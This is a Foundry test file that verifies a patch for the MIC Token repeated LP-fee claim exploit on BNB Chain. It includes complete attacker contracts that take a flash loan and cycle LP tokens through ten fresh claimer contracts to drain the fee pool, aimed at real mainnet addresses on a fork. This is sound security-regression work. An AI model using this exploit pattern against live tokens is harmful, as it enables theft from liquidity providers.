// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the MIC Token (Jan 2024) repeated LP-fee claim.
//
// The fix (patch/fix.diff): swapAndSendLPFee() no longer pays a pro-rata slice of
// amountLPFee to whoever holds LP tokens at the moment of the call. LP earns the LP
// fee only while it is escrowed in MICToken (stakeLP / unstakeLP), and each holder's
// claim is settled against a per-holder ledger (MasterChef-style accLPFeePerLP and
// lpFeeDebt). The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/MICToken.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-01-MIC_exp --match-path test/MIC_patch.sol -vv

interface IMICPatched is IERC20 {
    function swapManual() external;
    function amountLPFee() external view returns (uint256);
    // added by the patch
    function stakeLP(uint256 amount) external;
    function unstakeLP(uint256 amount) external;
    function lpStaked(address account) external view returns (uint256);
    function totalLPStaked() external view returns (uint256);
}

Uni_Pair_V3 constant FLASH_POOL = Uni_Pair_V3(0x92b7807bF19b7DDdf89b706143896d05228f3121);
Uni_Pair_V2 constant PAIR_BUSDT_MIC = Uni_Pair_V2(0xB3611B1cbDDB14bC847906BfB9c443AC724A54dC);
Uni_Pair_V2 constant PAIR_MIC_WBNB = Uni_Pair_V2(0xfEe55F16FD5Aec503B73146045b1474925a74dec);
Uni_Router_V2 constant PANCAKE_ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IMICPatched constant MIC_TOKEN = IMICPatched(0xb38C2D2d6A168D41AA8eB4CEAd47E01BadbDCF57);
IERC20 constant BUSDT_TOKEN = IERC20(0x55d398326f99059fF775485246999027B3197955);
IWBNB constant WBNB_TOKEN = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));

/// The DeFiHackLabs attack from test/MIC_exp.sol, moved into its own contract so it
/// can run against both versions (same calls, same amounts).
contract MICAttacker {
    uint256 private constant FLASH_BUSDT_AMOUNT = 1700e18;

    function run() external {
        FLASH_POOL.flash(address(this), FLASH_BUSDT_AMOUNT, 0, abi.encodePacked(uint8(0)));
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        MIC_TOKEN.approve(address(PANCAKE_ROUTER), type(uint256).max);
        PAIR_BUSDT_MIC.approve(address(PANCAKE_ROUTER), type(uint256).max);
        BUSDT_TOKEN.approve(address(PANCAKE_ROUTER), type(uint256).max);
        WBNB_TOKEN.approve(address(PANCAKE_ROUTER), type(uint256).max);

        _swap(address(BUSDT_TOKEN), address(MIC_TOKEN), BUSDT_TOKEN.balanceOf(address(this)) / 2);
        address[] memory path = new address[](2);
        path[0] = address(BUSDT_TOKEN);
        path[1] = address(WBNB_TOKEN);
        PANCAKE_ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(
            BUSDT_TOKEN.balanceOf(address(this)), 0, path, address(this), block.timestamp + 10
        );
        PANCAKE_ROUTER.addLiquidityETH{value: address(this).balance}(
            address(MIC_TOKEN), MIC_TOKEN.balanceOf(address(this)), 0, 0, address(this), block.timestamp + 10
        );

        // claim #0, then recycle the same LP through 10 fresh holders
        MIC_TOKEN.swapManual();
        MICLPFeeClaimer current = new MICLPFeeClaimer();
        PAIR_MIC_WBNB.transfer(address(current), PAIR_MIC_WBNB.balanceOf(address(this)));
        current.claim();
        for (uint256 i = 1; i < 10; ++i) {
            MICLPFeeClaimer next = new MICLPFeeClaimer();
            PAIR_MIC_WBNB.transferFrom(address(current), address(next), PAIR_MIC_WBNB.balanceOf(address(current)));
            next.claim();
            current = next;
        }
        current.remove();

        path[0] = address(WBNB_TOKEN);
        path[1] = address(BUSDT_TOKEN);
        PANCAKE_ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: address(this).balance}(
            0, path, address(this), block.timestamp + 10
        );
        BUSDT_TOKEN.transfer(address(FLASH_POOL), FLASH_BUSDT_AMOUNT + fee0);
    }

    function _swap(address tokenIn, address tokenOut, uint256 amount) private {
        address[] memory path = new address[](2);
        path[0] = tokenIn;
        path[1] = tokenOut;
        PANCAKE_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp + 10);
    }

    receive() external payable {}
}

contract MICLPFeeClaimer {
    constructor() {
        PAIR_MIC_WBNB.approve(msg.sender, type(uint256).max);
    }

    function claim() external {
        MIC_TOKEN.swapManual();
        BUSDT_TOKEN.transfer(msg.sender, BUSDT_TOKEN.balanceOf(address(this)));
    }

    function remove() external {
        PAIR_MIC_WBNB.approve(address(PANCAKE_ROUTER), type(uint256).max);
        MIC_TOKEN.approve(address(PANCAKE_ROUTER), type(uint256).max);
        PANCAKE_ROUTER.removeLiquidityETHSupportingFeeOnTransferTokens(
            address(MIC_TOKEN), PAIR_MIC_WBNB.balanceOf(address(this)), 0, 0, address(this), block.timestamp + 10
        );
        address[] memory path = new address[](2);
        path[0] = address(MIC_TOKEN);
        path[1] = address(WBNB_TOKEN);
        PANCAKE_ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(
            MIC_TOKEN.balanceOf(address(this)), 0, path, address(this), block.timestamp + 10
        );
        (bool success,) = msg.sender.call{value: address(this).balance}("");
        require(success, "Transfering BNB not successful");
    }

    receive() external payable {}
}

contract MICPatchTest is Test {
    // the 0.00331 BUSDT the original test deals right after the flash-loan receipt
    // (fee-on-transfer rounding); nothing is spent in between, so it is dealt up front
    uint256 constant DUST = 3_313_981_013_131_338;
    string constant PATCHED_RUNTIME = "patch/runtime/0xb38c2d2d6a168d41aa8eb4cead47e01badbdcf57.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 34_905_161);
        vm.label(address(MIC_TOKEN), "MIC");
        vm.label(address(PAIR_MIC_WBNB), "MIC_WBNB");
        vm.label(address(PAIR_BUSDT_MIC), "BUSDT_MIC");
        vm.label(address(PANCAKE_ROUTER), "Router");
        vm.label(address(BUSDT_TOKEN), "BUSDT");
    }

    function _applyPatch() internal {
        vm.etch(address(MIC_TOKEN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (MICAttacker attacker) {
        // CREATE2: the fork state already has code at this test contract's CREATE addresses
        // (the original test hits CreateCollision there), so use a fresh deployer address
        attacker = new MICAttacker{salt: keccak256("MIC patch test")}();
        deal(address(BUSDT_TOKEN), address(attacker), DUST);
    }

    /// Control: the unpatched token pays the same LP position 11 times.
    function test_vulnerable_exploitDrainsLPFee() public {
        MICAttacker attacker = _newAttacker();
        uint256 lpFeeBefore = MIC_TOKEN.amountLPFee();
        attacker.run();
        uint256 profit = BUSDT_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: amountLPFee before (MIC)", lpFeeBefore, 18);
        emit log_named_decimal_uint("vulnerable: amountLPFee after (MIC)", MIC_TOKEN.amountLPFee(), 18);
        emit log_named_decimal_uint("vulnerable: attacker BUSDT", profit, 18);
        assertGt(lpFeeBefore - MIC_TOKEN.amountLPFee(), 170e18, "LP-fee pool drained");
        assertGt(profit, 1800e18, "attacker profits");
    }

    /// Patched: the same attack earns no LP fee, cannot repay the flash loan and reverts;
    /// the LP-fee pool and the token's MIC are untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        MICAttacker attacker = _newAttacker();
        uint256 lpFeeBefore = MIC_TOKEN.amountLPFee();
        uint256 micHeld = MIC_TOKEN.balanceOf(address(MIC_TOKEN));

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: amountLPFee before (MIC)", lpFeeBefore, 18);
        emit log_named_decimal_uint("patched: amountLPFee after (MIC)", MIC_TOKEN.amountLPFee(), 18);
        emit log_named_decimal_uint("patched: attacker BUSDT", BUSDT_TOKEN.balanceOf(address(attacker)), 18);
        assertEq(MIC_TOKEN.amountLPFee(), lpFeeBefore, "LP-fee pool untouched");
        assertEq(MIC_TOKEN.balanceOf(address(MIC_TOKEN)), micHeld, "token keeps its accrued MIC");
        assertEq(BUSDT_TOKEN.balanceOf(address(attacker)), DUST, "attacker gains nothing");
    }

    /// Patched, mechanism level: holding LP without escrow earns nothing, so moving it
    /// to a fresh address earns nothing either.
    function test_patched_unstakedLPEarnsNothing() public {
        _applyPatch();
        address holder = makeAddr("holder");
        deal(address(PAIR_MIC_WBNB), holder, 10e18, true);
        uint256 lpFeeBefore = MIC_TOKEN.amountLPFee();
        vm.prank(holder);
        MIC_TOKEN.swapManual();
        assertEq(BUSDT_TOKEN.balanceOf(holder), 0, "no payout for a live LP balance");
        assertEq(MIC_TOKEN.amountLPFee(), lpFeeBefore, "pool unchanged");
    }

    /// The LP fee still reaches liquidity providers: two stakers split fees from a later
    /// buy pro rata, a second claim pays nothing, and unstaking returns the LP.
    function test_patched_stakersEarnLPFeeOnce() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address buyer = makeAddr("buyer");
        deal(address(PAIR_MIC_WBNB), alice, 10e18, true);
        deal(address(PAIR_MIC_WBNB), bob, 10e18, true);
        vm.startPrank(alice);
        PAIR_MIC_WBNB.approve(address(MIC_TOKEN), type(uint256).max);
        MIC_TOKEN.stakeLP(10e18);
        vm.stopPrank();
        vm.startPrank(bob);
        PAIR_MIC_WBNB.approve(address(MIC_TOKEN), type(uint256).max);
        MIC_TOKEN.stakeLP(10e18);
        vm.stopPrank();
        assertEq(MIC_TOKEN.totalLPStaked(), 20e18);
        assertEq(PAIR_MIC_WBNB.balanceOf(address(MIC_TOKEN)), 20e18, "LP escrowed in the token");

        // a buy accrues new LP fee
        uint256 lpFeeBefore = MIC_TOKEN.amountLPFee();
        deal(address(BUSDT_TOKEN), buyer, 500e18);
        vm.startPrank(buyer);
        BUSDT_TOKEN.approve(address(PANCAKE_ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BUSDT_TOKEN);
        path[1] = address(MIC_TOKEN);
        PANCAKE_ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(500e18, 0, path, buyer, block.timestamp);
        vm.stopPrank();
        uint256 accrued = MIC_TOKEN.amountLPFee() - lpFeeBefore;
        emit log_named_decimal_uint("new LP fee from the buy (MIC)", accrued, 18);
        assertGt(accrued, 0, "buy accrued LP fee");

        // alice claims her half
        vm.prank(alice);
        MIC_TOKEN.swapManual();
        uint256 alicePaid = BUSDT_TOKEN.balanceOf(alice);
        uint256 aliceFee = lpFeeBefore + accrued - MIC_TOKEN.amountLPFee();
        emit log_named_decimal_uint("alice claimed (MIC)", aliceFee, 18);
        emit log_named_decimal_uint("alice received (BUSDT)", alicePaid, 18);
        assertGt(alicePaid, 0, "alice is paid");
        assertApproxEqAbs(aliceFee, accrued / 2, 1e6, "alice gets exactly her pro-rata half");

        // claiming again pays nothing
        uint256 poolAfterAlice = MIC_TOKEN.amountLPFee();
        vm.prank(alice);
        MIC_TOKEN.swapManual();
        assertEq(BUSDT_TOKEN.balanceOf(alice), alicePaid, "second claim pays nothing");
        assertEq(MIC_TOKEN.amountLPFee(), poolAfterAlice, "pool unchanged by the second claim");

        // bob claims his half while unstaking, and gets his LP back
        vm.prank(bob);
        MIC_TOKEN.unstakeLP(10e18);
        uint256 bobFee = poolAfterAlice - MIC_TOKEN.amountLPFee();
        emit log_named_decimal_uint("bob claimed on unstake (MIC)", bobFee, 18);
        assertApproxEqAbs(bobFee, accrued / 2, 1e6, "bob gets his half");
        assertGt(BUSDT_TOKEN.balanceOf(bob), 0, "bob is paid");
        assertEq(PAIR_MIC_WBNB.balanceOf(bob), 10e18, "bob's LP returned");
        assertEq(MIC_TOKEN.lpStaked(bob), 0);
        assertEq(MIC_TOKEN.totalLPStaked(), 10e18);
    }
}
